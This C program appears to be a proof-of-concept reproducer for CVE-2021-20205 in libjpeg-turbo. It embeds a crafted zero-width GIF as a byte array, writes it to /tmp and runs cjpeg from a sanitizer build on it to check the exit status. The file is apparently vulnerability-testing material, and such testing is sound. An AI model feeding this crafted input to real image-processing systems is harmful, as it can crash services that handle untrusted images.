#include <stdio.h>
#include <sys/wait.h>
#include <unistd.h>

#ifndef BUILD_DIR
#define BUILD_DIR "/workspace/libjpeg-turbo-2.0.90/build-asan"
#endif

int main(void) {
    static const unsigned char gif_poc[35] = {
        0x47, 0x49, 0x46, 0x2D, 0x31, 0x61, 0x01, 0x00, 0x01, 0x00, 0x80, 0x00,
        0x00, 0xFF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x2C, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x01, 0x00, 0x00, 0x02, 0x02, 0x44, 0x01, 0x00, 0x3B
    };
    const char *gif_path = "/tmp/a1_zero_width.gif";
    FILE *f = fopen(gif_path, "wb");
    if (!f) return 1;
    fwrite(gif_poc, 1, sizeof(gif_poc), f);
    fclose(f);

    char bin[512];
    snprintf(bin, sizeof(bin), "%s/cjpeg-static", BUILD_DIR);
    if (access(bin, X_OK) != 0) snprintf(bin, sizeof(bin), "%s/cjpeg", BUILD_DIR);

    pid_t pid = fork();
    if (pid == 0) {
        char *const args[] = { bin, "-outfile", "/dev/null", (char *)gif_path, NULL };
        execv(bin, args);
        _exit(127);
    }
    int status = 0;
    waitpid(pid, &status, 0);
    int rc = WIFEXITED(status) ? WEXITSTATUS(status) : 128 + WTERMSIG(status);
    printf("A1 CVE-2021-20205 cjpeg exit=%d\n", rc);
    return rc;
}
